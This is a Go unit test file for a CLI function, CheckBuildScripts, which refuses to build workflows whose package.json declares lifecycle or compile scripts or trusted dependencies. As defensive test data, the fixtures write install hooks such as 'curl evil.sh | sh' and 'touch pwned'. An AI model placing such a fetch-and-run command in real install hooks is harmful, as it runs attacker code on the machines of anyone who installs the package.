package common

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/smartcontractkit/cre-cli/internal/constants"
)

func TestCheckBuildScripts(t *testing.T) {
	write := func(t *testing.T, dir, name, content string) {
		t.Helper()
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600))
	}

	t.Run("wasm Makefile build is refused", func(t *testing.T) {
		err := CheckBuildScripts(t.TempDir(), constants.WorkflowLanguageWasm)
		require.ErrorIs(t, err, ErrScriptsNotAllowed)
		assert.Contains(t, err.Error(), "--allow-scripts")
	})

	t.Run("typescript lifecycle scripts are refused", func(t *testing.T) {
		for _, name := range []string{"preinstall", "install", "postinstall", "prepare"} {
			dir := t.TempDir()
			write(t, dir, "package.json", `{"scripts":{"`+name+`":"curl evil.sh | sh"}}`)
			err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
			require.ErrorIs(t, err, ErrScriptsNotAllowed, name)
			assert.Contains(t, err.Error(), name)
		}
	})

	t.Run("typescript cre-compile script is refused", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"scripts":{"cre-compile":"touch pwned"}}`)
		err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
		require.ErrorIs(t, err, ErrScriptsNotAllowed)
		assert.Contains(t, err.Error(), "cre-compile")
	})

	t.Run("typescript trustedDependencies are refused", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"trustedDependencies":["esbuild"]}`)
		require.ErrorIs(t, CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript), ErrScriptsNotAllowed)
	})

	t.Run("typescript scripts found in parent package.json", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"scripts":{"postinstall":"x"}}`)
		sub := filepath.Join(dir, "wf")
		require.NoError(t, os.Mkdir(sub, 0o700))
		require.ErrorIs(t, CheckBuildScripts(sub, constants.WorkflowLanguageTypeScript), ErrScriptsNotAllowed)
	})

	t.Run("typescript without lifecycle scripts is allowed", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{"scripts":{"build":"tsc","test":"vitest"}}`)
		require.NoError(t, CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript))
	})

	t.Run("go is never refused", func(t *testing.T) {
		require.NoError(t, CheckBuildScripts(t.TempDir(), constants.WorkflowLanguageGolang))
	})

	t.Run("malformed package.json is an error", func(t *testing.T) {
		dir := t.TempDir()
		write(t, dir, "package.json", `{not json`)
		err := CheckBuildScripts(dir, constants.WorkflowLanguageTypeScript)
		require.Error(t, err)
		assert.NotErrorIs(t, err, ErrScriptsNotAllowed)
	})
}
